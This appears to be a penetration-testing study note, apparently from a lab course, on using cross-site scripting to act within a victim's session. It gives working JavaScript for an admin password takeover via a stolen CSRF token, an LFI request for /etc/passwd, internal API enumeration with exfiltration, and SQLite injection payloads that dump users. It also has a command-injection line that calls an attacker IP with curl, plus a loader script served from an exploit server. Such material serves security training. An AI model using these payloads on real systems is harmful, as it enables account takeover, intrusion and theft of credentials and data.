# Launching Attacks from the Victim's Session

XSS gives full control of the victim's session, so you can run any app functionality as them and, because the payload runs in their browser, reach internal apps they can see but you cannot. All payloads reuse the loader `<script src="https://exploitserver.htb/exploit"></script>` so you can edit the exploit server-side between admin-bot visits. Exfil server: see `cors.md` in `31. CSRF/`.

---

## Account Takeover

Password change needs no old password and is CSRF-token protected, but XSS can read the token and submit:

```js
// read token
var xhr = new XMLHttpRequest();
xhr.open('GET', '/home.php', false); xhr.withCredentials = true; xhr.send();
var doc = new DOMParser().parseFromString(xhr.responseText, 'text/html');
var token = encodeURIComponent(doc.getElementById('csrf_token').value);
// change password
var r = new XMLHttpRequest();
r.open('POST', '/home.php', false);
r.setRequestHeader('Content-type', 'application/x-www-form-urlencoded');
r.withCredentials = true;
r.send(`username=admin&email=admin@vulnerablesite.htb&password=pwned&csrf_token=${token}`);
```

## Chaining to LFI

Diff the victim's `/home.php` against yours to find admin-only endpoints, then test them. An `/admin.php?view=<file>` parameter is a classic LFI:

```js
xhr.open('GET', '/admin.php?view=../../../../etc/passwd', true);
```

Save exfiltrated HTML locally and open it to render (may need to also leak CSS/JS).

---

## Enumerating Internal APIs

Admin page references `https://api.internal-apis.htb/` (blocked externally). Hit it from the victim's browser.

- Match the CORS config the legit page uses. If its `fetch` has no `credentials: 'include'`, do **not** set `withCredentials` (otherwise a CORS error blocks you).
- Debug with a try/catch around a synchronous XHR (`async=false`) and exfiltrate the error:

```js
try {
  var xhr = new XMLHttpRequest();
  xhr.open('GET', 'https://api.internal-apis.htb/v1/sessions', false);
  xhr.withCredentials = true; xhr.send();
  var msg = xhr.responseText;
} catch (error) { var msg = error; }   // NetworkError -> fix CORS/creds
```

- Bearer auth: read it from `localStorage` and set `Authorization` via `setRequestHeader`.
- Directory brute-force: loop a wordlist, request each endpoint, exfil those with status != 404.

---

## Exploiting Internal Web Apps I (SQLi)

Reach an internal login app via XSS. Confirm SQLi with `'` in the username (HTTP 500 SQL error). Then (SQLite):

```
auth bypass:  ' OR '1'='1'-- -
tables:       ' UNION SELECT 1,2,3,group_concat(tbl_name) FROM sqlite_master-- -
schema:       ' UNION SELECT 1,2,3,group_concat(sql) FROM sqlite_master WHERE name='users'-- -
dump:         ' UNION SELECT id,username,password,info FROM users-- -
```

Each payload goes in the `uname` POST field via XHR, with the response exfiltrated. Needs the internal app to allow the vulnerable app's origin via CORS.

---

## Exploiting Internal Web Apps II (Command Injection)

Internal "status checker" runs `curl <input>`. Confirm OOB, then run commands:

```
confirm:  | curl -k https://10.10.14.144:4443?pwn      (hit lands on exfil server)
exploit:  | id                                          -> uid=0(root) gid=0(root)
```

Send as `webapp_selector=<url-encoded payload>` POST to `/check`, exfiltrate the base64 response. Same methodology as any command injection, just proxied through the victim's browser.
